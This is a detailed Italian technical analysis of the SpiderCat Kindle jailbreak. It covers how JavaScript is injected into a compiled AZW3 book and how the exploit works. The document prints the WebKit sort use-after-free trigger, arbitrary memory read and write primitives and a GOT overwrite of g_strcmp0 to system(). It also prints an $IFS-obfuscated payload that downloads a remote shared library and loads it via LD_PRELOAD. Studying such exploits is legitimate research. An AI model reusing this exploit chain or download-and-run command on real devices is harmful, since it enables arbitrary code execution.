# SpiderCat — Analisi Tecnica Completa

## Repo
- **URL**: https://github.com/KindleModding/SpiderCat
- **Clone locale**: `repos/SpiderCat/`
- **File**: 3 Python + 1 JSON + 1 XHTML + 1 CSS + 1 PNG + 1 AZW3 prebuilt

## Panoramica

SpiderCat è un jailbreak per Kindle firmware **5.16.3 → 5.19.5** (hard-float builds).
Patchato dalla 5.19.6 (sandbox iframe webreader).

Funziona come un **libro AZW3 fixed-layout** che esegue JavaScript nel webreader
sfruttando un **use-after-free in `JSArray::sort()`** del WebKit.

Autore: **sparky** (KindleModding community).

---

## Architettura file

| File | Ruolo | LOC |
|------|-------|-----|
| `build.py` | Orchestratore: genera frammenti JS, invoca kindlegen, patcha il binario, re-key | ~490 |
| `azwjs.py` | Libreria MOBI/AZW3: parser PalmDB, localizzazione slot, patching binario | ~860 |
| `derive_offsets.py` | Estrazione costanti per-firmware da binari ELF (nm + readelf) | ~190 |
| `offsets.json` | Database: 83 entry {modello-versione → offset} | ~308 KB |
| `page.xhtml` | Pagina visibile durante l'exploit ("JAILBREAK IN PROGRESS") | 25 |
| `style.css` | Stile della pagina | 32 |
| `cover.png` | Thumbnail libreria (visibile su 5.19.x) | - |
| `spidercat.azw3` | Build pre-compilata pronta all'uso | - |

---

## Il vettore: fixed-layout KF8 con JS injection

### Perché funziona
1. I libri KF8 **fixed-layout** vengono renderizzati dal webreader Kindle in un WebKit che **esegue JavaScript**
2. `kindlegen` (compilatore Amazon) **rimuove i tag `<script>`** dal sorgente XHTML
3. Ma il file binario compilato viene renderizzato **così com'è** dal WebKit
4. Quindi: si iniettano `<script>` **dopo** la compilazione, direttamente nel binario

### La tecnica di injection (azwjs.py)
1. Il sorgente XHTML contiene **div placeholder** riempiti di `"Q"` ripetuti:
   ```html
   <div id="S0" class="patch-slot">QQQQQQ...3500 volte...QQQQQQ</div>
   ```
2. `kindlegen -c0` (no compression) compila il libro → i "QQQ" finiscono nei record PDB
3. Il patcher localizza i pattern `QQQ...` nei record binari
4. Li **sovrascrive con `<script>...</script>`**, mantenendo la lunghezza identica
5. Indici INDX, FDST, trailing-entry descriptors restano validi

### Meta OPF necessarie
```xml
<meta name="fixed-layout" content="true"/>
<meta name="original-resolution" content="1264x1680"/>
```
Senza `fixed-layout`, il libro è reflowable e il JS non viene eseguito.

---

## azwjs.py — Parser/Patcher MOBI in dettaglio

### Classe `Mobi`
Parsa la struttura PalmDB del file AZW3:

| Campo | Offset nel file | Descrizione |
|-------|----------------|-------------|
| `num_records` | byte 76-77 (u16 BE) | Numero totale record nella tabella PDB |
| `offs[]` | byte 78 + i*8 (u32 BE) | Offset di ogni record |
| `sizes[]` | calcolato da offs | Dimensione di ogni record |
| `h0` | rec(0) | Header record MOBI7 |
| `exth` | dentro h0 (marker "EXTH") | Record EXTH come dict {id: bytes} |
| `boundary` | EXTH tag 121 | Indice record header KF8 (separa MOBI7/KF8) |
| `firstres` | h0 + 0x6C | Primo record risorsa (immagini, etc.) |
| `h8` | rec(boundary) | Header KF8 |
| `text_records` | h8 + 8 | Conteggio record testo KF8 |
| `text_start` | boundary + 1 | Primo record testo KF8 |

### 4 canali di injection
| Canale | Sorgente HTML | Target nel binario | Capacità |
|--------|--------------|-------------------|----------|
| **inline** (`--js`) | `<div id="S{n}">QQQ</div>` | `<script>...</script>` | ~3.2 KB/slot, N slot |
| **chunked** (`--js-big`) | come inline | `var __azwjs$p=''; ... eval()` | Arbitrario |
| **media** (`--js-media`) | GIF rotta (base64) | Record media → `kindle:embed:XXXX?mime=text/javascript` | ~36 byte |
| **onload** (`--js-onload`) | `class="AO_QQQ"` | `onload="..."` | ~400 byte |

SpiderCat usa solo il canale **inline** con slot multipli.

### Record-crossing
Un singolo slot può attraversare più record PDB (ognuno ~4 KB).
- `scan_run()` traccia il Q-run attraverso i record
- I trailing-entry descriptors (fino a ~12 byte a fine record) vengono **saltati** dal reader
- `align_crossings()` assicura che ogni giunzione di record cada su un **token boundary** JS:
  - Caratteri sicuri: `" \t\n\r;,{}=()'+"` (`WS_SAFE`)
- Nella modalità chunked, i string literals vengono spezzati: `'...A' + 'B...'`

### Canale media (kindle:embed)
- Una GIF rotta (GCT flag settato, zero table entries) viene rigettata dal converter di kindlegen
- kindlegen la salva come "media resource record" raw
- Il patcher sovrascrive quel record con JS
- Il `<script src="kindle:embed:0001?mime=text/javascript">` la carica

### Indici kindle:embed
Usano un alfabeto base-32 proprietario: `0123456789ABCDEFGHIJKLMNOPQRSTUV`, zero-padded a 4 chars.
Funzione `k8_index(n)` converte un indice 1-based nel record list.

### Builder loop (fit retry)
La classe `Builder` itera fino a 10 volte:
1. Genera il sorgente con slot di dimensione X
2. Compila con kindlegen
3. Verifica che tutti i marker sono trovabili nel binario
4. Se un payload non entra nello slot → aumenta la dimensione di 512 e riprova

---

## L'exploit JavaScript

### Struttura dei frammenti
Il JS è diviso in frammenti sequenziali, ognuno in uno slot `<script>` separato:
1. **HELPERS** (~1.5 KB): funzioni core condivise
2. **T.push(...)** chunks (N frammenti): tabella firmware, divisa per entrare in slot da ~3.2 KB
3. **RUNNER** (~2 KB): logica principale dell'exploit

Tutti eseguiti nello stesso scope globale, in ordine di slot ID.

### HELPERS — Funzioni core

#### `S(x)` — Status display
Aggiorna `#status` nella pagina + `console.log("U5:" + x)` per debug.

#### `f(d)` — double → [lo32, hi32]
Converte un IEEE 754 double nella coppia di 32-bit words (little-endian order).
Implementazione manuale senza DataView (non disponibile nel vecchio WebKit).
```
f(0) → [0, 0]
f(NaN) → [0, 0x7ff80000]
f(Infinity) → [0, 0x7ff00000]
```

#### `mk(lo, hi)` — [lo32, hi32] → double
Inverso di `f()`. Ricostruisce il double da due 32-bit words.

#### `R(A)` — Sort UAF trigger
**LA PRIMITIVA FONDAMENTALE.** Trigger della use-after-free:

```javascript
function R(A) {
  var o = null;
  var arr = [{
    toString: function() {
      // 1. Espande l'array → riallocazione del backing store
      for (var i = 0; i < 0x200; i++) arr.push(0x41414141);
      // 2. Alloca un oggetto arguments sull'heap
      o = (function(a,b) { return arguments; })(1..20);
      return "z0";
    }
  }, A, A, A, A, A];
  arr.sort();
  return o;  // arguments con backing store dangling
}
```

**Meccanismo:**
- `arr.sort()` confronta elementi → invoca `toString()` sul primo
- Il callback fa `arr.push(0x41414141)` × 512 → il backing store dell'array viene riallocato
- Il vecchio backing store è **liberato ma ancora referenziato** dall'ordinamento
- L'oggetto `arguments` (20 elementi) viene allocato nella memoria appena liberata
- Il sort continua a scrivere il valore `A` (il double controllato dall'attacker) **sopra i campi dell'oggetto arguments**
- `o[2]` (terzo argomento) finisce sovrapposto al dato scritto dal sort

#### `rd64(addr)` — Lettura arbitraria 8 byte
```javascript
function rd64(a) {
  var r = R(a * Math.pow(2, -1074));  // Codifica indirizzo come denormalized double
  K.push(r);  // Mantiene il riferimento (evita GC)
  var w = f(r[2]);  // Legge il double all'offset 2 dell'arguments
  return [w[0], w[1], "ok"];  // [lo32, hi32, status]
}
```
L'indirizzo `a` moltiplicato per `2^-1074` (il più piccolo double denormalizzato positivo) produce un double il cui bit pattern è esattamente `a`. Quando il sort scrive questo double nello slot dell'arguments object, l'oggetto corrotto "punta" all'indirizzo `a`, e leggere `r[2]` restituisce i byte a quell'indirizzo.

#### `wr64(addr, lo, hi)` — Scrittura arbitraria 8 byte
```javascript
function wr64(a, lo, hi) {
  var r = R(a * Math.pow(2, -1074));
  K.push(r);
  r[2] = mk(lo, hi);  // Scrive il double costruito all'offset 2
  return "ok";
}
```
Stesso meccanismo di `rd64`, ma **assegna** un valore all'offset corrotto → scrive 8 byte all'indirizzo target.

#### `rd32(a)` — Wrapper per letture 32-bit
```javascript
function rd32(a) {
  var v = rd64(a);
  return v[2] === "ok" ? (v[0] >>> 0) : 0xffffffff;
}
```

### Array `K[]`
Tutti gli oggetti `arguments` corrotti vengono pushati in `K[]` per impedire al garbage collector di liberarli. Se il GC liberasse un oggetto che l'exploit sta usando come primitiva di lettura/scrittura, il processo crasherebbe.

---

## Il RUNNER — Logica dell'exploit

### Costanti
```javascript
var LO = 0x40000000;  // ASLR libc range low  (ARM32 userspace)
var HI = 0xc0000000;  // ASLR libc range high
```

### Passo 1: Fingerprint del firmware
```javascript
// webreader è non-PIE, mappato a 0x8000 o 0x10000
var base = (rd64(0x10000)[0] === 0x464c457f) ? 0x10000 : 0x8000;
// 0x464c457f = "\x7fELF" (magic number ELF, little-endian)
var ee = rd64(base + 0x18)[0];  // e_entry dall'ELF header
```
L'entry point è **unico per build firmware** e serve come chiave di lookup nella tabella T[].

### Passo 2: Lookup nella tabella T[]
Layout piatto di T[]:
```
Per ogni famiglia firmware:
  T[p+0] = e_entry          ← match key
  T[p+1] = system_offset    ← offset system() in libc
  T[p+2] = g_strcmp0_got     ← GOT slot da sovrascrivere
  T[p+3] = got_lo           ← range GOT webreader (low)
  T[p+4] = got_hi           ← range GOT webreader (high)
  T[p+5] = webreader_base   ← base address
  T[p+6] = n                ← numero candidate pairs
  Poi per ogni candidate:
    T[p+7+2*i]   = got_slot
    T[p+7+2*i+1] = libc_offset
```

L'exploit scorre T[] cercando `T[p] === ee`. Quando trova un match:

### Passo 3: Risoluzione base libc (Strategia 1 — Candidates)
```javascript
for (i = 0; i < n && !libc; i++) {
  v = rd64(T[p+7+2*i]);           // Legge il GOT slot
  b = (v[0] - T[p+8+2*i]) >>> 0;  // Sottrae l'offset libc
  if ((b & 0xFFF) === 0 && b > LO && b < HI)
    libc = b;                       // Page-aligned + nel range ASLR → trovata!
}
```
Ogni candidate è uno slot GOT del webreader che importa una funzione libc.
Se il dynamic linker ha già risolto quella funzione (non lazy), il GOT slot contiene l'indirizzo runtime.
`indirizzo_runtime - offset_in_libc = base_libc`

Validazione: il risultato deve essere **page-aligned** (ultimi 12 bit = 0) e nel range 0x40000000–0xC0000000.

### Passo 4: Risoluzione base libc (Strategia 2 — link_map walk, fallback)
Se nessun candidate funziona (tutti lazy, non ancora risolti):

#### `find_lmhead(minc, glo, ghi)`
Cerca l'head della linked list `link_map` del dynamic linker:
- Parte da `(minc - 4)` (sotto il GOT slot candidato più basso)
- Cerca un puntatore `p` tale che:
  - `p` è nel range [glo, ghi] e allineato a 4
  - `*p == 0` (il main executable ha `l_addr == 0` perché non è PIE)
  - `*(p+8)` punta a un indirizzo valido (il `l_ld` del link_map)

#### `find_libc(head)`
Cammina la linked list link_map (max 64 nodi):
- Per ogni nodo, legge `l_name` (offset +4)
- Cerca la stringa `"/lib/lib"` (come 2×u32: `0x62696c2f` e `0x62696c2f`) seguita da `"c"` (`0x63`)
- Questo è il path di libc.so.6, es. `/lib/libc.so.6`
- Trovato → `l_addr` (offset +0) è la base libc

### Passo 5: Forgiatura GOT — g_strcmp0 → system
```javascript
var system_addr = (libc + sys) >>> 0;  // Indirizzo assoluto di system()
var vc = rd64(gg);                      // Legge valore attuale GOT g_strcmp0
wr64(gg, system_addr, vc[1]);          // Sovrascrive: g_strcmp0 → system
```
- `gg` è `g_strcmp0_got` dalla tabella T[]
- Dopo la scrittura, ogni chiamata a `g_strcmp0()` nel processo diventa `system()`

### Passo 6: Trigger via XMLHttpRequest
```javascript
var x = new XMLHttpRequest();
x.open("GET", "http://127.0.0.1?;COMMAND", false);
x.send(null);
```
Il WebKit processa l'URL e internamente chiama `g_strcmp0()` passando parti della stringa URL.
Dopo la sovrascrittura GOT → `system("http://127.0.0.1?;COMMAND")`.
- `http://127.0.0.1?` fallisce silenziosamente
- `;` separa il prossimo comando shell

### Perché g_strcmp0?
`g_strcmp0()` è una funzione GLib (string comparison null-safe) usata dal WebKit internamente.
È il target ideale perché:
1. Ha uno slot GOT nel webreader (importata via PLT)
2. Viene chiamata con stringhe controllabili (parti dell'URL)
3. Ha la stessa signature di `system()`: un singolo `const char*`

---

## Il payload: CMD

```
curl$IFS-o$IFS/tmp/jb.so$IFS''https://kindlemodding.org/spidercat/jb.so;chmod$IFS+x$IFS/tmp/jb.so;lipc-set-prop$IFS''com.lab126.system$IFS''updateWaveform$IFS''LD_PRELOAD=/tmp/jb.so
```

Decodificato (spazi al posto di `$IFS`, rimozione di `''`):
```bash
curl -o /tmp/jb.so https://kindlemodding.org/spidercat/jb.so
chmod +x /tmp/jb.so
lipc-set-prop com.lab126.system updateWaveform LD_PRELOAD=/tmp/jb.so
```

### Trucchi shell encoding
- **`$IFS`**: Internal Field Separator di bash, di default uno spazio. Usato perché gli spazi non sono safe nell'URL
- **`$IFS''`** (con apici vuoti): necessario prima di lettere per terminare il nome della variabile. Senza, `$IFShttps` verrebbe interpretato come la variabile `IFShttps` (vuota)
- **Nessuno spazio** nell'intero comando: tutto il CMD è un singolo token URL

### Passi del payload
1. **curl**: scarica `jb.so` (shared library del jailbreak) dal server kindlemodding.org
2. **chmod**: la rende eseguibile
3. **lipc-set-prop**: usa il LIPC (Lab126 Inter-Process Communication) di Amazon per settare la proprietà `updateWaveform` del servizio `com.lab126.system` al valore `LD_PRELOAD=/tmp/jb.so`. Il prossimo processo che legge questa proprietà caricherà la libreria.

---

## derive_offsets.py — Estrazione costanti per-firmware

### Input
Tre binari dal rootfs del firmware Kindle:
- `lib/libc.so.6`
- `usr/lib/libwebkitgtk-1.0.so.0`
- `usr/bin/webreader`

### Costanti estratte

| Costante | Funzione usata | Binario | Descrizione |
|----------|---------------|---------|-------------|
| `e_entry` | `readelf -h` | webreader | Entry point ELF (fingerprint build) |
| `system` | `nm -D --defined-only` | libc | Offset di `system()` dalla base |
| `g_strcmp0_got` | `readelf -r` (R_ARM_JUMP_SLOT) | webreader | Slot GOT di g_strcmp0 |
| `free_got` | `readelf -r` | webreader | Slot GOT di free (non usato dal runner) |
| `candidates` | cross-ref GOT webreader × nm libc | entrambi | Lista `[got_slot, libc_offset]` per ogni simbolo libc importato da webreader |
| `webreader_base` | `readelf -lW` (primo PT_LOAD) | webreader | vaddr prima sezione LOAD (non-PIE) |
| `webreader_got_lo` | `readelf -lW` (ultimo PT_LOAD) | webreader | Inizio range RW (page-aligned) |
| `webreader_got_hi` | `readelf -lW` (ultimo PT_LOAD) | webreader | Fine range RW (page-aligned) |
| `O[]` | `nm -D` | libc | Offset di strlen, strcmp, atoi, memcpy, getenv, __strdup, __getpid, __clock_gettime, qsort |
| `__environ` | `nm -D` | libc | Offset di __environ |
| `g_get_current_time_got` | `readelf -r` | libwebkitgtk | GOT slot di g_get_current_time |
| `webkit_index` | `readelf -d` (DT_NEEDED) | webreader | Posizione di libwebkitgtk nella lista NEEDED + 2 |
| `libc_index` | `readelf -d` (DT_NEEDED) | webreader | Posizione di libc nella lista NEEDED + 2 |

### Funzione `candidates()`
Per ogni `R_ARM_JUMP_SLOT` relocation nel webreader:
1. Estrae il nome del simbolo
2. Se il simbolo è definito in libc (via `nm -D`), produce la coppia `(got_slot_addr, symbol_offset_in_libc)`

Questo genera tipicamente ~50 coppie per firmware (es. PW6-5.19.5 ha 51 candidates).

### Funzione `candidates_named()`
Come `candidates()` ma include anche il nome del simbolo come terzo elemento — per debug/ispezione.

---

## build.py — Processo di build

### Costanti di configurazione
```python
TITLE = "SpiderCat"
AUTHOR = "sparky"
OUT = "spidercat.azw3"
RES_W, RES_H = 1264, 1680   # PW6 (bellatrix4) screen
SLOT = 3500                   # Byte di padding per slot
ASIN = None                   # None = random ogni build
LIBC_LO = 0x40000000         # Range ASLR ARM32
LIBC_HI = 0xC0000000
```

### Pipeline

#### 1. Caricamento database
```python
db = load_db("offsets.json")  # 83 entry
```

#### 2. Raggruppamento per e_entry
```python
groups = group_by_e_entry(db)  # → 12 gruppi (molti modelli condividono webreader)
```

#### 3. Deduplicazione famiglie
Per ogni gruppo e_entry:
- `dedupe_families()`: rimuove entry con signature identica (stesso system offset + stessi candidates)
- `filter_family_unique()`: per ogni famiglia, tiene solo i candidate la cui coppia (got, offset) è **unica** in quel gruppo — un candidate condiviso tra famiglie diverse potrebbe false-resolve alla famiglia sbagliata

#### 4. Build tabella piatta
```python
table, report = build_table(groups)
```
Produce la lista piatta di valori per T[]: `[e_entry, system, g_strcmp0_got, got_lo, got_hi, base, n, (got_slot, libc_offset)*n, ...]`

#### 5. Chunking tabella
```python
chunks = chunk_table(table, max_bytes=3200)
```
Spezza la tabella in chunk da max 3200 byte (devono entrare in slot da 3500 con overhead del tag `<script>` e di `T.push()`).

#### 6. Generazione frammenti JS
```python
frags = generate_fragments(table)
# → [HELPERS, T.push(chunk1), T.push(chunk2), ..., RUNNER]
```
Il RUNNER template ha i placeholder `@@COMMAND@@`, `@@LIBC_LO@@`, `@@LIBC_HI@@` sostituiti.

#### 7. Compilazione KF8
`_assemble_kf8()`:
1. Crea directory temporanea `/tmp/spidercat_book_src/`
2. Genera `content.opf` con meta fixed-layout
3. Genera `page.xhtml` con gli slot (div con `"Q" * 3500`) iniettati prima di `</body>`
4. Genera `toc.ncx` e `style.css`
5. Copia eventuale cover image
6. Invoca `kindlegen -c0 content.opf -o book.azw3`

#### 8. Patching
Per ogni frammento JS:
1. `Mobi(book)` parsa il file compilato
2. `find_slots()` localizza i pattern QQQ nel binario
3. `patch_fragments()` sovrascrive ogni slot con `<script>` + JS escaped

#### 9. Re-keying
`_rekey(src, dst, asin, title, author)`:
- Genera ASIN casuale: `"B0SRT" + 4 hex random`
- Calcola PalmDB unique-ID seed: hash dell'ASIN (`uid = sum(uid*31 + c) & 0xFFFFFFFF`)
- Aggiunge record EXTH: 113 (ASIN), 501 ("PDOC"), 503 (title), 504 (title), 100 (author)
- Ricalcola tabella offset record (il record 0 cambia dimensione)

Scopo: forzare il Kindle scanner a re-indicizzare il libro (SDR/cc.db cache usa ASIN + unique-ID).

#### 10. Cover/thumbnail patch
`_patch_cover_and_thumbnail()` (richiede Pillow):
- Cover: PNG 1600×2560 (EXTH 201 → record firstres + indice)
- Thumbnail: JPEG 300×480 quality 90 (EXTH 202 → record firstres + indice)
- Usa `_replace_records()` per sostituire record di dimensione diversa ricalcolando la tabella offset

---

## offsets.json — Struttura database

### Key format
`"Modello-versione"`, es: `"PW6-5.19.5"`, `"KT4-5.16.3"`, `"Colorsoft-5.18.0.1.0.1"`

### Campi per entry
```json
{
  "O": ["0x905c1", ...],           // Offset di 9 funzioni libc (strlen, strcmp, atoi, memcpy, getenv, __strdup, __getpid, __clock_gettime, qsort)
  "O_syms": ["strlen", ...],       // Nomi corrispondenti
  "__environ": "0x180558",          // Offset __environ
  "g_get_current_time_got": "...",  // GOT slot in libwebkitgtk
  "webkit_index": 13,              // Posizione in DT_NEEDED + 2
  "libc_index": 36,                // Posizione in DT_NEEDED + 2
  "webreader_base": "0x10000",     // vaddr primo PT_LOAD
  "webreader_got_lo": "0x78000",   // Range RW low
  "webreader_got_hi": "0x7b000",   // Range RW high
  "system": "0x43b70",             // Offset system() in libc
  "g_strcmp0_got": "0x7969c",       // GOT slot target per la forgiatura
  "free_got": "0x7941c",           // GOT slot free (unused nel runner)
  "candidates": [["0x7903c","0x6624c"], ...],  // (got_slot, libc_offset) pairs
  "libc_md5": "fd727562...",        // Hash dei binari sorgente
  "webkit_md5": "a4206920...",
  "webreader_md5": "24c37e2c...",
  "model": "PW6",                  // Modello Kindle
  "bin_url": "https://s3.amazonaws.com/firmwaredownloads/...",  // URL OTA firmware
  "e_entry": "0x34a64",            // Entry point webreader
  "version": "5.19.5"              // Versione firmware
}
```

### Nota: campi usati dal runner vs campi informativi
Il runner JS usa SOLO: `e_entry`, `system`, `g_strcmp0_got`, `webreader_got_lo/hi`, `webreader_base`, `candidates`.
Gli altri campi (`O[]`, `__environ`, `webkit_index`, ecc.) sono usati da versioni precedenti dell'exploit o per debug.

### Copertura
- **11 modelli**: PW4, PW5, PW6, KT4, KT5, KT6, KOA3, Scribe, Scribe3, Colorsoft, ScribeColorsoft
- **38 versioni firmware**: da 5.16.3 a 5.19.6
- **12 e_entry unici**: molti modelli con la stessa versione condividono il build webreader
- **83 entry totali**, che si riducono a ~15-20 "famiglie" dopo deduplicazione

### Condivisione e_entry (esempi)
- `0x34a64`: PW6, KT6, Scribe, ScribeColorsoft, Colorsoft (tutti 5.19.5)
- `0x34a98`: PW6, KT6, ScribeColorsoft, Scribe, Scribe3, Colorsoft (tutti 5.19.6)
- `0x15bc8`: PW5-5.19.2, KT5-5.19.2.0.1

---

## Mitigazione 5.19.6

La 5.19.6 NON ha corretto il bug WebKit (l'UAF in JSArray::sort è ancora presente).
Ha patchato il **vettore di ingresso**: il webreader ora renderizza i libri fixed-layout in un **iframe sandboxed** che impedisce l'esecuzione degli script iniettati.

Gli offset per 5.19.6 sono nel database (derivabili) ma l'exploit non può raggiungere il codice JS.

---

## Verifica su firmware reale (KOA3 5.18.2.1.1)

Binari estratti dal rootfs del firmware `update_kindle_all_new_oasis_v2_5.18.2.1.1.bin` e verificati:

| Offset | Da offsets.json | Da firmware reale | Match |
|--------|-----------------|-------------------|-------|
| e_entry (webreader) | `0x15b80` | `0x15b80` | ✅ |
| g_strcmp0_got | `0x6e878` | `0x6e878` (R_ARM_JUMP_SLOT) | ✅ |
| system (libc) | `0x39b48` | `0x39b48` (GLOBAL FUNC 44B) | ✅ |
| __environ (libc) | `0x130bb0` | `0x130bb0` (GLOBAL OBJ 4B) | ✅ |
| webreader_base | `0x8000` | `0x8000` (Ghidra image base) | ✅ |
| webreader_got_lo/hi | `0x6e000`–`0x70000` | .got@`0x6e1f0` (2620B) | ✅ |
| libc_md5 | `a6f3aea4...` | `a6f3aea4...` | ✅ |
| webreader_md5 | `fa261939...` | `fa261939...` | ✅ |
| webkit_md5 | `84765632...` | `84765632...` | ✅ |

### Analisi Ghidra (ARM:LE:32:v7)

- **2006 funzioni** identificate in webreader
- **80 cross-references** a `g_strcmp0` PLT stub — conferma uso massiccio, ogni chiamata diventa `system()` dopo la GOT overwrite
- PLT stub: `adr r12, 0x14584` → `add r12, r12, #0x5a000` → `ldr pc, [r12, #0x2f4]!` → risolve a GOT `0x6e878`
- webreader linka 30 librerie (libwebkitgtk, libc, libMobi, liblipc, libgtk, libcairo, libsoup, libpango...)
- glibc 2.20, kernel target 2.6.32

### Binari firmware correlati estratti

| File | Size | Note |
|------|------|------|
| `webreader` | 382 KB | ELF 32-bit ARM EABI5, ARMHF, dynamically linked |
| `libc.so.6` (→ libc-2.20.so) | 1.2 MB | glibc 2.20 |
| `libwebkitgtk-1.0.so.0` | 20 MB | Da squashfs `webkit-gtk.sqsh` |
| `libYJSDK-shared.so` | 3.1 MB | SDK KFX Amazon (target kfx-dedrm PLT hook) |

Path locale: `firmware/KOA3-5.18.2.1.1/extracted/`

---

## Note per lavoro futuro

- L'architettura di azwjs.py è riusabile: il parsing MOBI/PalmDB e il meccanismo di slot/patching sono generici
- Il meccanismo UAF sort è specifico del WebKit vecchio del Kindle (basato su una versione molto datata)
- Il LIPC (lipc-set-prop/lipc-get-prop) è il meccanismo IPC principale del Kindle — usato anche da altri tool/jailbreak
- kindlegen è necessario per il build ma non più distribuito da Amazon come standalone. Incluso in Kindle Previewer.
